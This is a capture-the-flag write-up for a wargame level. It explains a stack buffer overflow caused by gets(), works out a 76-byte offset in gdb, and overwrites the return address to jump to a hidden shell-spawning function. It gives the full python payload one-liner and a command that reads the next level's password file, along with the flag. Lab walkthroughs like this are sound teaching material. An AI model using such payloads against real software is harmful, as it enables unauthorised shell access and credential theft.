### level1 – stack buffer overflow to `run`

---

### 1. Vulnerability analysis

- **Vulnerable function**: The binary uses `gets()`, which does **not** perform bounds checking on user input.
- **Hidden function**: There is a function named `run` at address `0x08048444` that executes `system("/bin/sh")`.
- **Goal**: Overwrite the saved return address (EIP) on the stack so that when the vulnerable function returns, execution jumps to `run` instead of back to `main`.

### 2. Finding the offset

Using `gdb`, different input lengths were tested to see when the program crashes:

- **76 bytes**: Program returns normally → 76 bytes fill the buffer + saved registers.
- **86 bytes**: Program crashes with `EIP = 0x41414141` (`'AAAA'`) → we control the return address.

So **76 bytes** of padding are needed to reach the saved return address.

### 3. Exploit payload

The payload is:

- 76 bytes of padding (`'A' * 76`)
- followed by the **little-endian** address of `run`: `0x08048444` → `"\x44\x84\x04\x08"`.

```bash
(python -c "print 'A' * 76 + '\x44\x84\x04\x08'"; cat) | ./level1
```

Here the `python -c ...` part prints the exploit string once, and `cat` then keeps stdin open so that the spawned `/bin/sh` does not immediately exit.

### 4. Result and flag

- The program prints: `Good... Wait what?`.
- `cat` keeps stdin open so the spawned `/bin/sh` stays interactive.

From the shell:

```bash
cat /home/user/level2/.pass
# 53a4a712787f40ec66c3c26c1f4b164dcad5552b038bb0addd69bf5bf6fa8e77
```

